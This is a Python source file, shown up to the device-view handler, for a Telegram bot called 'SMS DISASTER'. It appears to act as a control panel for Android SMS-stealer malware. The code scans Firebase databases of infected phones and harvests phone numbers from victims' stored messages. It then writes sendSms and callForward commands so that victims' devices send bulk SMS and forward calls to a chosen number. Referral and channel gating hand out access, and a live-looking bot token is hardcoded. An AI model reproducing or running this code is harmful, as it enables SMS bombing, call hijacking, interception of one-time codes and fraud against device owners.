"""
SMS DISASTER Bot v9
====================
Admin: 3 buttons — Online Devices | Send Bulk SMS | Admin
Admin panel: Auth Users | Firebases (remove dead, pull, dupes, see, add)
             Check | Refer Channel setting

User: 3 buttons — Refer Link | Send Bulk SMS (needs refer) | Add Firebase (needs channel join)
      Call Fwd button → "In Progress"
      After 10 min refer expires → must refer again
      Channel join = entry gate for Add Firebase (no refer needed)
"""

import os, re, json, time, asyncio, logging, traceback, hashlib, secrets, random, string
from typing import Any, Dict, List, Optional, Tuple
from enum import Enum

import aiohttp
from aiohttp import web as _web
from aiogram import Bot, Dispatcher, F, types
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton

# ── CONFIG ────────────────────────────────────────────────────────────────────
BOT_TOKEN    = os.getenv("BOT_TOKEN",  "8949990309:AAH7HkIwnRifQ_Fy2NgWwbk91-2E7zhWz-A")
ADMIN_ID     = int(os.getenv("ADMIN_ID", "8693300983"))
FIREBASE_KEY = "lord"
REFER_CHANNEL= "@usethispanel"   # channel for Add Firebase entry gate

_DATA_DIR    = "/data" if os.path.isdir("/data") else "."
_SCAN_DIR    = os.path.join(_DATA_DIR, "scans")
FB_LIST_FILE = os.path.join(_DATA_DIR, "fb_sources.json")
AUTH_FILE    = os.path.join(_DATA_DIR, "auth_users.json")
INDEX_FILE   = os.path.join(_DATA_DIR, "dev_index.json")
REFER_FILE   = os.path.join(_DATA_DIR, "refer_codes.json")

os.makedirs(_SCAN_DIR, exist_ok=True)

FB_REQUEST_TIMEOUT     = 15
FB_DEEP_SCAN_MAX_BYTES = 6 * 1024 * 1024
FB_CLIENTS_MAX_BYTES   = 4 * 1024 * 1024
FB_MESSAGES_PER_CLIENT = 100
FB_RETRY_MAX           = 2
FB_RETRY_BACKOFF       = 1.5

CONCURRENCY  = 20
DEV_PAGE     = 5
REFER_MINS   = 10
SMS_MAX      = 10000
SMS_SLOW_MS  = 0.3

class FBStatus(Enum):
    SUCCESS=1; EMPTY_DATA=2; TOO_LARGE=3; ACCESS_DENIED=4; NOT_FOUND=5
    TIMEOUT=6; HTTP_ERROR=7; CONNECTION_ERROR=8; INVALID_JSON=9; INVALID_STRUCTURE=10

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger(__name__)

bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp  = Dispatcher(storage=MemoryStorage())

class S(StatesGroup):
    WAIT_FB_URL  = State()
    WAIT_FB_TXT  = State()
    WAIT_AUTH_UN = State()
    WAIT_SMS_TGT = State()
    WAIT_SMS_MSG = State()
    WAIT_SMS_QTY = State()
    WAIT_U_FB    = State()   # user adding single firebase
    WAIT_CF_NUM  = State()   # call forward number input
    WAIT_CF_SIM  = State()   # call forward SIM selection

# ── DISK ──────────────────────────────────────────────────────────────────────
def _jload(p, d):
    try:
        if os.path.exists(p):
            with open(p,"r",encoding="utf-8") as f: return json.load(f)
    except: pass
    return d

def _jsave(p, d):
    try:
        os.makedirs(os.path.dirname(os.path.abspath(p)),exist_ok=True)
        tmp=p+".tmp"
        with open(tmp,"w",encoding="utf-8") as f: json.dump(d,f)
        os.replace(tmp,p)
    except Exception as e: log.error(f"_jsave({p}): {e}")

def _fb_key(url): return hashlib.md5(url.encode()).hexdigest()[:16]
def _sp(url): return os.path.join(_SCAN_DIR,f"{_fb_key(url)}.json")
def _sl(url): return _jload(_sp(url),{"online":[],"total":0,"offline":0,"scanned_at":0})
def _ss(url,d): _jsave(_sp(url),d)
def _sd(url):
    try: os.remove(_sp(url))
    except: pass

def _fb_load(): return _jload(FB_LIST_FILE,[])
def _fb_save(d): _jsave(FB_LIST_FILE,d)

def _normalize(url):
    try:
        u=url.strip()
        if not u.startswith("http"): return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u: return None
        u=u.rstrip("/")
        while u.endswith(".json"): u=u[:-5].rstrip("/")
        return u
    except: return None

def _short(url):
    try: return url.split("://",1)[-1].split(".",1)[0][:22]
    except: return url[:22]

def _fb_add(url):
    norm=_normalize(url)
    if not norm: return "invalid"
    data=_fb_load()
    if any(x["url"]==norm for x in data): return "duplicate"
    data.append({"url":norm,"added_at":int(time.time())}); _fb_save(data); return "added"

def _fb_remove_idx(idx):
    data=_fb_load()
    if 0<=idx<len(data):
        url=data[idx]["url"]; data.pop(idx); _fb_save(data); _sd(url); return True
    return False

def _fb_remove_urls(urls):
    data=_fb_load(); before=len(data)
    removed=[x["url"] for x in data if x["url"] in urls]
    data=[x for x in data if x["url"] not in urls]; _fb_save(data)
    for u in removed: _sd(u)
    return before-len(data)

def _fb_dedup():
    data=_fb_load(); seen=set(); cleaned=[]
    for x in data:
        if x["url"] not in seen: seen.add(x["url"]); cleaned.append(x)
    removed=len(data)-len(cleaned); _fb_save(cleaned); return removed

# ── AUTH ──────────────────────────────────────────────────────────────────────
def _auth_load(): return _jload(AUTH_FILE,[])
def _auth_save(d): _jsave(AUTH_FILE,d)

def _auth_add_timed(uid,username,mins):
    un=(username or "").lstrip("@").lower()
    data=_auth_load(); expires=int(time.time())+mins*60
    for x in data:
        if x.get("uid")==uid and uid!=0:
            x["expires_at"]=max(x.get("expires_at",0),expires)
            x["username"]=un or x.get("username","")
            _auth_save(data); return
    data.append({"username":un,"uid":uid,"expires_at":expires,"role":"timed","added_at":int(time.time())})
    _auth_save(data)

def _auth_add_manual(username):
    un=username.lstrip("@").lower(); data=_auth_load()
    for x in data:
        if x.get("username")==un:
            x["expires_at"]=0; x["role"]="admin_grant"; _auth_save(data); return
    data.append({"username":un,"uid":0,"expires_at":0,"role":"admin_grant","added_at":int(time.time())})
    _auth_save(data)

def _auth_remove_idx(idx):
    data=_auth_load()
    if 0<=idx<len(data):
        un=data[idx].get("username","?"); data.pop(idx); _auth_save(data); return un
    return None

def _auth_cleanup():
    data=_auth_load(); now=int(time.time())
    cleaned=[x for x in data if x.get("expires_at",0)==0 or x.get("expires_at",0)>now]
    if len(cleaned)!=len(data): _auth_save(cleaned)

def _has_refer_access(user: types.User) -> bool:
    """Check if user has active timed refer access."""
    if user.id==ADMIN_ID: return True
    _auth_cleanup(); data=_auth_load(); now=int(time.time())
    un=(user.username or "").lower()
    for x in data:
        if x.get("uid")==user.id or (un and x.get("username")==un):
            exp=x.get("expires_at",0)
            if exp==0 or exp>now: return True
    return False

def _is_admin(user: types.User): return user.id==ADMIN_ID

def _user_expires_at(user: types.User) -> int:
    data=_auth_load(); now=int(time.time())
    un=(user.username or "").lower()
    for x in data:
        if x.get("uid")==user.id or (un and x.get("username")==un):
            return x.get("expires_at",0)
    return -1

# ── CHANNEL CHECK ─────────────────────────────────────────────────────────────
async def _check_channel(uid: int) -> bool:
    """Check if user has joined REFER_CHANNEL."""
    try:
        member=await bot.get_chat_member(REFER_CHANNEL, uid)
        return member.status not in ("left","kicked","restricted")
    except Exception: return False

# ── REFERRAL ──────────────────────────────────────────────────────────────────
def _refer_load(): return _jload(REFER_FILE,{"by_uid":{},"by_code":{}})
def _refer_save(d): _jsave(REFER_FILE,d)

def _refer_get_or_create(uid,username):
    data=_refer_load(); uid_str=str(uid)
    if uid_str in data["by_uid"]: return data["by_uid"][uid_str]
    code=secrets.token_urlsafe(8)
    data["by_uid"][uid_str]=code
    data["by_code"][code]={"uid":uid,"username":username,"uses":0,"created_at":int(time.time())}
    _refer_save(data); return code

def _refer_use(code,new_uid,new_username):
    data=_refer_load()
    if code not in data["by_code"]: return False,0
    entry=data["by_code"][code]; referrer_uid=entry["uid"]
    if referrer_uid==new_uid: return False,0
    entry["uses"]+=1; _refer_save(data)
    _auth_add_timed(new_uid,new_username,REFER_MINS)
    _auth_add_timed(referrer_uid,entry.get("username",""),REFER_MINS)
    return True,referrer_uid

# ── INDEX ─────────────────────────────────────────────────────────────────────
def _index_load(): return _jload(INDEX_FILE,[])
def _index_save(d): _jsave(INDEX_FILE,d)
_dead_urls: List[str]=[]

# ── msh_1.py Firebase fetch (exact) ──────────────────────────────────────────
def build_fb_endpoint(base_url,path="",query=""):
    try:
        base=base_url.strip().rstrip("/")
        p=(path or "").strip().strip("/")
        q=(query or "").strip().lstrip("?")
        url=f"{base}/.json" if not p else f"{base}/{p}/.json"
        if q: url+=f"?{q}"
        return url
    except: return f"{base_url.rstrip('/')}/.json"

async def fb_get_json(session,url,*,timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_DEEP_SCAN_MAX_BYTES,retries=FB_RETRY_MAX):
    last_err=""; attempt=0
    while attempt<=retries:
        attempt+=1
        try:
            async with session.get(url,timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                st=resp.status
                if st==413: return None,FBStatus.TOO_LARGE,"HTTP 413"
                cl=resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl)>max_bytes: return None,FBStatus.TOO_LARGE,f"CL {cl}"
                body=b""
                try:
                    async for chunk in resp.content.iter_chunked(8192):
                        body+=chunk
                        if len(body)>max_bytes: return None,FBStatus.TOO_LARGE,"too large"
                except Exception as e: return None,FBStatus.CONNECTION_ERROR,f"read:{e}"
                text=body.decode("utf-8",errors="ignore").strip()
                if st in (401,403): return None,FBStatus.ACCESS_DENIED,f"HTTP {st}"
                if st==404: return None,FBStatus.NOT_FOUND,"404"
                if st in (408,504):
                    last_err=f"HTTP {st}"
                    if attempt<=retries: await asyncio.sleep(FB_RETRY_BACKOFF**attempt); continue
                    return None,FBStatus.TIMEOUT,last_err
                if st==429 or 500<=st<600:
                    last_err=f"HTTP {st}"
                    if attempt<=retries: await asyncio.sleep(FB_RETRY_BACKOFF**attempt); continue
                    return None,FBStatus.HTTP_ERROR,last_err
                if st>=400: return None,FBStatus.HTTP_ERROR,f"HTTP {st}"
                if not text or text=="null": return None,FBStatus.EMPTY_DATA,"null/empty"
                try: data=json.loads(text)
                except json.JSONDecodeError as e: return None,FBStatus.INVALID_JSON,f"json:{e}"
                if data is None: return None,FBStatus.EMPTY_DATA,"null data"
                return data,FBStatus.SUCCESS,""
        except asyncio.TimeoutError:
            last_err="timeout"
            if attempt<=retries: await asyncio.sleep(FB_RETRY_BACKOFF**attempt); continue
            return None,FBStatus.TIMEOUT,last_err
        except aiohttp.ClientConnectorError as e:
            return None,FBStatus.CONNECTION_ERROR,f"conn:{e}"
        except Exception as e:
            last_err=str(e)
            if attempt<=retries: await asyncio.sleep(FB_RETRY_BACKOFF**attempt); continue
            return None,FBStatus.CONNECTION_ERROR,last_err
    return None,FBStatus.CONNECTION_ERROR,last_err

def _is_online(info):
    if not isinstance(info,dict): return False
    st=info.get("status")
    if st is True or st==1: return True
    if isinstance(st,str) and st.strip().lower() in ("true","online","1","active","yes"): return True
    if info.get("active") is True or info.get("isOnline") is True or info.get("online") is True: return True
    return False

def _get_mob_nos(info):
    phones=[]
    if not isinstance(info,dict): return phones
    raw=[info.get(k) for k in ("mobNo","mob_no","mobile","phoneNumber","phone","altPhone",
         "number","contact","mobile_number","mobileNo","mobileNumber","msisdn","sim1","sim2",
         "sim1Number","sim2Number")]
    for key in ("sim_info","simInfo","sims"):
        node=info.get(key)
        if isinstance(node,list):
            for item in node:
                if isinstance(item,dict):
                    for k in ("number","phone","mobile","msisdn"):
                        if item.get(k): raw.append(item[k])
        elif isinstance(node,dict):
            for item in node.values():
                if isinstance(item,dict):
                    for k in ("number","phone","mobile","msisdn"):
                        if item.get(k): raw.append(item[k])
    for r in raw:
        if r:
            d=re.sub(r"\D","",str(r))
            if len(d)==12 and d.startswith("91"): d=d[2:]
            elif len(d)==11 and d.startswith("0"): d=d[1:]
            if len(d)==10 and d[0] in "6789" and d not in phones: phones.append(d)
    return phones

_PP=[
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number|no\.?|num)[\s:\-]*([6-9]\d{9})\b',re.I),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(?:Jio|Airtel|Vi|Vodafone|BSNL)\s+(?:Number|No\.?)?\s*[:\-]?\s*([6-9][0-9]{9})',re.I),
    re.compile(r'(?:your\s+)?(?:mobile|mob\.?|phone|contact|whatsapp)\s+(?:no\.?|number)?\s*[:\-]\s*(?:\+?91[-\s]?)([6-9][0-9]{9})',re.I),
    re.compile(r'(?:Number|No\.?|Mob|Phone)\s*[:\-]\s*([6-9][0-9]{9})',re.I),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
]

def extract_phones_from_messages(msgs):
    found=[]
    try:
        if not isinstance(msgs,dict): return found
        for msg in msgs.values():
            if not isinstance(msg,dict): continue
            text=str(msg.get("body") or msg.get("message") or msg.get("text") or "")
            for pat in _PP:
                for num in pat.findall(text):
                    d=re.sub(r'[^0-9]','',num)
                    if len(d)==10 and d[0] in '6789' and d not in found: found.append(d)
                    elif len(d)==12 and d.startswith('91') and d[2] in '6789':
                        c=d[2:]
                        if c not in found: found.append(c)
    except: pass
    return found

async def fetch_online_devices(fb_url):
    session=aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        clients_data=None; messages_node={}
        # Root first (no auth)
        root_url=build_fb_endpoint(fb_url,"")
        data,status,err=await fb_get_json(session,root_url,max_bytes=FB_DEEP_SCAN_MAX_BYTES)
        if status==FBStatus.SUCCESS and isinstance(data,dict):
            cn=data.get("clients") if isinstance(data.get("clients"),dict) else data.get("devices")
            mn=data.get("messages")
            if isinstance(cn,dict): clients_data=cn; log.info(f"[FB] root OK {len(cn)} | {_short(fb_url)}")
            if isinstance(mn,dict): messages_node=mn
        # Fallback clients.json (no auth)
        if clients_data is None:
            curl=build_fb_endpoint(fb_url,"clients")
            cd,cs,ce=await fb_get_json(session,curl,max_bytes=FB_CLIENTS_MAX_BYTES)
            if cs==FBStatus.SUCCESS and isinstance(cd,dict):
                clients_data=cd; log.info(f"[FB] clients OK {len(cd)} | {_short(fb_url)}")
            else:
                log.warning(f"[FB] both failed {cs} | {_short(fb_url)}"); return {}
        if not clients_data: return {}
        online_cl=[(cid,info) for cid,info in clients_data.items()
                   if isinstance(info,dict) and _is_online(info)]
        log.info(f"[FB] Online {len(online_cl)}/{len(clients_data)} | {_short(fb_url)}")

        async def _process(cid,info):
            phones=_get_mob_nos(info)
            m_data=messages_node.get(cid) if isinstance(messages_node,dict) else None
            if not isinstance(m_data,dict):
                q=f'orderBy="%24key"&limitToLast={FB_MESSAGES_PER_CLIENT}'
                if FIREBASE_KEY: q+=f'&auth={FIREBASE_KEY}'
                fu=build_fb_endpoint(fb_url,f"messages/{cid}",query=q)
                fd,fs,_=await fb_get_json(session,fu,max_bytes=FB_CLIENTS_MAX_BYTES,retries=1)
                if fs==FBStatus.SUCCESS and isinstance(fd,dict): m_data=fd
            if isinstance(m_data,dict) and m_data:
                for mp in extract_phones_from_messages(m_data):
                    if mp not in phones: phones.append(mp)
            if not phones:
                q2='orderBy="%24key"&limitToLast=200'
                if FIREBASE_KEY: q2+=f'&auth={FIREBASE_KEY}'
                fu2=build_fb_endpoint(fb_url,f"messages/{cid}",query=q2)
                fd2,fs2,_=await fb_get_json(session,fu2,max_bytes=FB_CLIENTS_MAX_BYTES,retries=1)
                if fs2==FBStatus.SUCCESS and isinstance(fd2,dict) and fd2:
                    for mp in extract_phones_from_messages(fd2):
                        if mp not in phones: phones.append(mp)
            if not phones: log.warning(f"[NO-PHONE] {_short(fb_url)} {cid}")
            return cid,{"cid":cid,"phones":phones}

        sem=asyncio.Semaphore(CONCURRENCY)
        async def _bounded(cid,info):
            async with sem: return await _process(cid,info)
        results=await asyncio.gather(*[asyncio.create_task(_bounded(c,i)) for c,i in online_cl],
                                      return_exceptions=True)
        out={}
        for r in results:
            if isinstance(r,Exception) or r is None: continue
            cid,payload=r; out[cid]=payload
        return out
    except Exception as e:
        log.error(f"fetch_online_devices({fb_url}): {e}"); return {}
    finally:
        await session.close()

async def scan_firebase(fb_url):
    devices=await fetch_online_devices(fb_url)
    online_list=[{"cid":cid,"phones":p["phones"]} for cid,p in devices.items()]
    result={"online":online_list,"total":len(online_list),"offline":0,
            "scanned_at":int(time.time()),"fb_url":fb_url}
    _ss(fb_url,result); return result

async def run_full_scan(fbs):
    global _dead_urls; _dead_urls=[]
    sem=asyncio.Semaphore(10)
    async def _one(fb):
        async with sem: return fb["url"],await scan_firebase(fb["url"])
    results=await asyncio.gather(*[asyncio.create_task(_one(fb)) for fb in fbs],return_exceptions=True)
    index=[]
    for r in results:
        if isinstance(r,Exception): continue
        fb_url,res=r
        if not res.get("online"): _dead_urls.append(fb_url)
        for entry in res.get("online",[]):
            if entry.get("phones"):
                index.append({"fb_url":fb_url,"cid":entry["cid"],"phones":entry["phones"]})
    _index_save(index)
    log.info(f"Full scan: {len(index)} with phones | {len(_dead_urls)} dead")

# ── SMS SENDER ────────────────────────────────────────────────────────────────
async def send_sms_bulk(target,message,quantity,mode,progress_cb):
    index=_index_load()
    if not index: return 0,0
    quantity=min(quantity,SMS_MAX)
    total_sent=0; total_failed=0; rnd=0
    async with aiohttp.ClientSession() as session:
        async def _put(fb_url,cid):
            path=f"{fb_url.rstrip('/')}/clients/{cid}/webhookEvent/sendSms.json?auth={FIREBASE_KEY}"
            payload=json.dumps({"from":1,"to":target,"message":message,"isSended":False})
            try:
                async with session.put(path,data=payload,
                                       headers={"Content-Type":"application/json"},
                                       timeout=aiohttp.ClientTimeout(total=10)) as r:
                    return r.status<400
            except Exception as e:
                log.warning(f"SMS PUT fail {cid}: {e}"); return False
        while total_sent<quantity:
            rnd+=1; remaining=quantity-total_sent
            batch=index[:]; random.shuffle(batch); batch=batch[:min(len(batch),remaining)]
            if mode=="turbo":
                res=await asyncio.gather(*[asyncio.create_task(_put(e["fb_url"],e["cid"])) for e in batch],
                                          return_exceptions=True)
                for r in res:
                    if r is True: total_sent+=1
                    else: total_failed+=1
            else:
                for e in batch:
                    ok=await _put(e["fb_url"],e["cid"])
                    if ok: total_sent+=1
                    else: total_failed+=1
                    await asyncio.sleep(SMS_SLOW_MS)
            await progress_cb(total_sent,total_failed,rnd,quantity)
            if total_sent>=quantity: break
    return total_sent,total_failed

# ── CALL FORWARD (index.html exact) ─────────────────────────────────────────
async def send_call_forward(target: str, activate: bool, sim: int, progress_cb) -> tuple:
    """
    PUT clients/{id}/webhookEvent/callForward.json?auth=lord
    activate:   {from:sim, to:target, isForwarded:true, isActive:true}
    deactivate: {isActive:false, isForwarded:false}
    sim: 0=both(1+2), 1=SIM1, 2=SIM2
    """
    index = _index_load()
    if not index: return 0, 0
    sims = [1, 2] if sim == 0 else [sim]
    ok = 0; fail = 0

    async with aiohttp.ClientSession() as session:
        async def _put_cf(fb_url, cid, s):
            path = f"{fb_url.rstrip('/')}/clients/{cid}/webhookEvent/callForward.json?auth={FIREBASE_KEY}"
            if activate:
                payload = json.dumps({"from": s, "to": target, "isForwarded": True, "isActive": True})
            else:
                payload = json.dumps({"isActive": False, "isForwarded": False})
            try:
                async with session.put(path, data=payload,
                                       headers={"Content-Type": "application/json"},
                                       timeout=aiohttp.ClientTimeout(total=10)) as r:
                    return r.status < 400
            except Exception as e:
                log.warning(f"CF PUT fail {cid} SIM{s}: {e}"); return False

        last_edit = time.time()
        for i, entry in enumerate(index):
            fb_url = entry["fb_url"]; cid = entry["cid"]
            for s in sims:
                res = await _put_cf(fb_url, cid, s)
                if res: ok += 1
                else: fail += 1
            # progress every 5 devices
            if i % 5 == 4 or i == len(index)-1:
                await progress_cb(ok, fail, i+1, len(index))
            await asyncio.sleep(0)
    return ok, fail

# ── UI ────────────────────────────────────────────────────────────────────────
BAR="━━━━━━━━━━━━━━━━━━━━━━"
HEADER="𝗦𝗠𝗦 𝗗𝗜𝗦𝗔𝗦𝗧𝗘𝗥"

def _btn(text,cb): return InlineKeyboardButton(text=text,callback_data=cb)
def _url_btn(text,url): return InlineKeyboardButton(text=text,url=url)

# ADMIN: 3 main buttons
def kb_admin_home():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices","online:0"),
         _btn("📨 Send Bulk SMS","sms_start"),
         _btn("⚙️ Admin","admin_panel")],
    ])

# ADMIN PANEL
def kb_admin_panel():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("👥 Auth Users","auth_list")],
        [_btn("🔥 Firebases","fb_panel")],
        [_btn("✅ Check","check")],
        [_btn("🏠 Home","home")],
    ])

# FIREBASES sub-panel
def kb_fb_panel():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("🗑 Remove Dead","fb_dead"),    _btn("📤 Pull Firebases","pull_fb")],
        [_btn("🔁 Remove Dupes","fb_dedup"),  _btn("👁 See Firebases","fb_list")],
        [_btn("➕ Add Firebase","fb_add"),    _btn("📄 Bulk Add","fb_bulk")],
        [_btn("🔙 Admin","admin_panel")],
    ])

# USER: 3 buttons
def kb_user_home():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("🔗 Refer Link","my_refer"),
         _btn("📨 Send Bulk SMS","user_sms"),
         _btn("📲 Forwarding Name","call_fwd")],
        [_btn("➕ Add Firebase","user_fb_add")],
    ])

def kb_back_home(): return InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home","home")]])
def kb_back_admin(): return InlineKeyboardMarkup(inline_keyboard=[[_btn("🔙 Admin","admin_panel")]])
def kb_back_fb(): return InlineKeyboardMarkup(inline_keyboard=[[_btn("🔙 Firebases","fb_panel")]])

def kb_online(index,page):
    total=len(index); total_pages=max(1,(total+DEV_PAGE-1)//DEV_PAGE)
    start=page*DEV_PAGE; chunk=index[start:start+DEV_PAGE]; rows=[]
    for i_local,entry in enumerate(chunk):
        idx=start+i_local
        phones=entry.get("phones",[]); ph_str=f"+91{phones[0]}" if phones else "—"
        rows.append([_btn(f"📱 {ph_str}",f"dev_view:{idx}")])
    nav=[]
    if page>0: nav.append(_btn("⬅️ Prev",f"online:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}","noop"))
    if page<total_pages-1: nav.append(_btn("Next ➡️",f"online:{page+1}"))
    rows.append(nav)
    rows.append([_btn("🔄 Refresh","do_scan"),_btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_device(dev_idx,phones):
    rows=[]
    for i,ph in enumerate(phones):
        rows.append([_btn(f"📞 +91{ph}",f"dev_num:{dev_idx}:{i}")])
    rows.append([_btn("🔙 Online Devices","online:0"),_btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_num_action(dev_idx,ph_idx):
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📨 Send SMS to this number",f"sms_to:{dev_idx}:{ph_idx}")],
        [_btn("🔙 Back",f"dev_view:{dev_idx}"),_btn("🏠 Home","home")],
    ])

def kb_fb_list(data):
    rows=[]
    for i,fb in enumerate(data):
        rows.append([_btn(f"🔥 {_short(fb['url'])}",f"fb_detail:{i}"),_btn("❌",f"fb_rm:{i}")])
    rows.append([_btn("🔙 Firebases","fb_panel")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_detail(idx):
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Scan Now",f"fb_scan:{idx}"),_btn("❌ Remove",f"fb_rm:{idx}")],
        [_btn("🔙 Back","fb_list"),_btn("🏠 Home","home")],
    ])

def kb_auth_list(data):
    rows=[]
    for i,u in enumerate(data):
        exp=u.get("expires_at",0)
        label=f"@{u.get('username','?')} ({'perm' if exp==0 else time.strftime('%H:%M',time.localtime(exp))})"
        rows.append([_btn(label,"noop"),_btn("❌",f"auth_rm:{i}")])
    rows.append([_btn("➕ Add User","auth_add"),_btn("🔙 Admin","admin_panel")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

# ── GUARDS ────────────────────────────────────────────────────────────────────
async def _deny(c): await c.answer("⛔ Access denied.",show_alert=True)
async def _deny_msg(m): await m.answer("⛔ Access denied.")

def _home_kb(user): return kb_admin_home() if _is_admin(user) else kb_user_home()
def _home_txt(): return f"<b>☠️ {HEADER}</b>\n<code>{BAR}</code>"

# ── /start ────────────────────────────────────────────────────────────────────
@dp.message(CommandStart())
async def h_start(m: types.Message, state: FSMContext):
    await state.clear()
    args=m.text.split(maxsplit=1)[1] if len(m.text.split())>1 else ""
    if args.startswith("ref_"):
        code=args[4:]
        if _has_refer_access(m.from_user) and not _is_admin(m.from_user):
            await m.answer("✅ Already have access.",reply_markup=_home_kb(m.from_user)); return
        ok,_=_refer_use(code,m.from_user.id,m.from_user.username or "")
        if ok:
            await m.answer(
                f"✅ Access granted for <b>{REFER_MINS} minutes</b>!\n"
                f"You can now use Send Bulk SMS and Add Firebase.",
                reply_markup=kb_user_home())
        else:
            await m.answer("❌ Invalid link or can't use your own.")
        return
    await m.answer(_home_txt(),reply_markup=_home_kb(m.from_user))

@dp.callback_query(F.data=="home")
async def cb_home(c: types.CallbackQuery, state: FSMContext):
    await state.clear(); await c.answer()
    await c.message.edit_text(_home_txt(),reply_markup=_home_kb(c.from_user))

@dp.callback_query(F.data=="noop")
async def cb_noop(c: types.CallbackQuery): await c.answer()

# ── ADMIN PANEL ───────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="admin_panel")
async def cb_admin_panel(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    await c.message.edit_text(f"<b>⚙️ Admin Panel</b>\n<code>{BAR}</code>",
                              reply_markup=kb_admin_panel())

@dp.callback_query(F.data=="fb_panel")
async def cb_fb_panel(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load()
    await c.message.edit_text(
        f"<b>🔥 Firebases — {len(fbs)}</b>\n<code>{BAR}</code>",
        reply_markup=kb_fb_panel())

# ── CHECK ─────────────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="check")
async def cb_check(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load(); index=_index_load()
    total_on=len(index); last_ts=0
    for fb in fbs:
        s=_sl(fb["url"])
        if s.get("scanned_at",0)>last_ts: last_ts=s["scanned_at"]
    last_str=time.strftime("%d/%m %H:%M",time.localtime(last_ts)) if last_ts else "never"
    await c.message.edit_text(
        f"<b>✅ Check</b>\n<code>{BAR}</code>\n"
        f"🔥 Firebase sources: <b>{len(fbs)}</b>\n"
        f"📱 Online with phone: <b>{total_on}</b>\n"
        f"🕐 Last scan: <b>{last_str}</b>\n"
        f"👥 Auth users: <b>{len(_auth_load())}</b>\n"
        f"🔑 FB Secret: <code>{FIREBASE_KEY}</code>\n"
        f"📢 Channel: <b>{REFER_CHANNEL}</b>",
        reply_markup=kb_admin_panel())

# ── PULL FIREBASES ────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="pull_fb")
async def cb_pull_fb(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources.",reply_markup=kb_fb_panel()); return
    content="\n".join(fb["url"] for fb in fbs).encode("utf-8")
    fname=f"firebase_urls_{time.strftime('%Y%m%d_%H%M')}.txt"
    await c.message.answer_document(types.BufferedInputFile(content,filename=fname),
                                    caption=f"📤 <b>{len(fbs)}</b> Firebase URLs")

# ── ONLINE DEVICES (admin only) ───────────────────────────────────────────────
@dp.callback_query(F.data.startswith("online:"))
async def cb_online(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    page=int(c.data.split(":")[1]); fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources.",reply_markup=kb_admin_home()); return
    index=_index_load()
    if not index:
        await c.message.edit_text("⏳ No scan data. Tap Refresh.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn("🔄 Scan Now","do_scan"),_btn("🏠 Home","home")]])); return
    await c.message.edit_text(
        f"<b>📡 Online — {len(index)} devices</b>\n<code>{BAR}</code>\nTap a number.",
        reply_markup=kb_online(index,page))

@dp.callback_query(F.data=="do_scan")
async def cb_do_scan(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources.",reply_markup=kb_admin_home()); return
    await c.message.edit_text(f"⏳ Scanning <b>{len(fbs)}</b> sources…")
    await run_full_scan(fbs)
    index=_index_load()
    await c.message.edit_text(
        f"<b>📡 Online — {len(index)} devices</b>\n<code>{BAR}</code>\nTap a number.",
        reply_markup=kb_online(index,0))

@dp.callback_query(F.data.startswith("dev_view:"))
async def cb_dev_view(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    dev_idx=int(c.data.split(":")[1]); index=_index_load()
    if dev_idx>=len(index):
        await c.message.edit_text("⚠️ Index expired. Refresh.",reply_markup=kb_admin_home()); return
    entry=index[dev_idx]; phones=entry.get("phones",[])
    if not phones:
        lines=["<b>📱 Device</b>",f"<code>{BAR}</code>","<i>No phone numbers found.</i>"]
    else:
        lines=["<b>📱 Phone Numbers</b>",f"<code>{BAR}</code>","Tap a number:",""]
        for ph in phones: lines.append(f"  📞 <code>+91 {ph[:5]} {ph[5:]}</code>")
    await c.message.edit_text("\n".join(lines),reply_markup=kb_device(dev_idx,phones))

